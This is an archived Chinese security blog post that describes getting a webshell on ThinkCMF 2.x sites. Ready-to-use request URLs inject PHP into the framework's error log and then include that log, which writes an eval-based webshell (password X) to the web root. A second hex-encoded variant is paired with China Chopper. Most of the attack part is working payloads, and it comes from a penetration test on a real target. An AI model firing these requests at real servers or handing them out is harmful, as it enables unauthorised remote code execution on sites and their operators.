---
title: ThinkCMF缓存getshell
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/7506.html
published_at: '2020-01-10'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- PHP
- VulCMS
- 日常
summary: 前一阵子接到个项目，目标站是thinkCMF2.X搭建的，试过网上很多方法无法拿下，本地搭了个环境测试了下，最终成功拿下
license: 版权归原作者所有
content_hash: sha256:7dfb65c0745ce7f1249bf41e249a5c61319b63ed580901fd1ecdc8725c00240a
---

> **原文标题**：ThinkCMF缓存getshell
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/7506.html>
> **发布日期**：2020-01-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

前一阵子接到个项目，目标站是`thinkCMF2.X`搭建的，试过网上很多方法无法拿下，本地搭了个环境测试了下，最终成功拿下

由于`thinkcmf2.x`使用了`thinkphp3.x`作为开发框架，默认情况下启用了报错日志并且开启了模板缓存，导致可以使用加载一个不存在的模板来将生成一句话的`PHP`代码写入`data/runtime/Logs/Portal`目录下的日志文件中，再次包含该日志文件即可在网站根目录下生成一句话木马`m.php`

日志文件格式为`YY_MM_DD.log`，如当前日期为2019年12月12日，日志文件为`19_12_12.log`，完整路径为`data/runtime/Logs/Portal/19_12_12.log`

## 测试成功的环境

### Linux

- 宝塔[PHP7.2]

### Windwos

- PHPstudy PHP7.1

### Payload1：

首先访问`http://target.domain/?a=display&templateFile=%3C?php%20file_put_contents(%27m.php%27,%27%3C%3fphp+eval($_POST[%22X%22])%3b%3F%3E%27);die();?%3E`

![image-20200110232754375](./images/01.webp)

然后请求`http://target.domain/?a=display&templateFile=data/runtime/Logs/Portal/YY_MM_DD.log`

![image-20200110232929112](./images/02.webp)

即可在`http://target.domain/`根目录生成`m.php`，密码是X

![image-20200110233013338](./images/03.webp)

### Payload2:

首先访问`http://target.domain/?a=display&templateFile=%3C%3F%70%68%70%20%65%76%61%6C%28%24%5F%50%4F%53%54%5BX%5D%29%3B%3F%3E`

然后菜刀连接`http://target.domain/?a=display&templateFile=data/runtime/Logs/Portal/YY_MM_DD.log`，密码同样是X
